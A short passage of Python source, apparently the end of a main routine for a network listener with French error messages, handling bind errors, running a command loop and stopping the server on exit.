              f"Impossible d'ecouter sur {args.host}:{args.port}: {e} "
              "(sur un VPS derriere NAT, utilisez --host 0.0.0.0)")
        raise SystemExit(1)
    except RuntimeError as e:
        print(stdOutput("error") + str(e))
        raise SystemExit(1)
    try:
        srv.cli_loop()
    except KeyboardInterrupt:
        print()
    finally:
        srv.stop()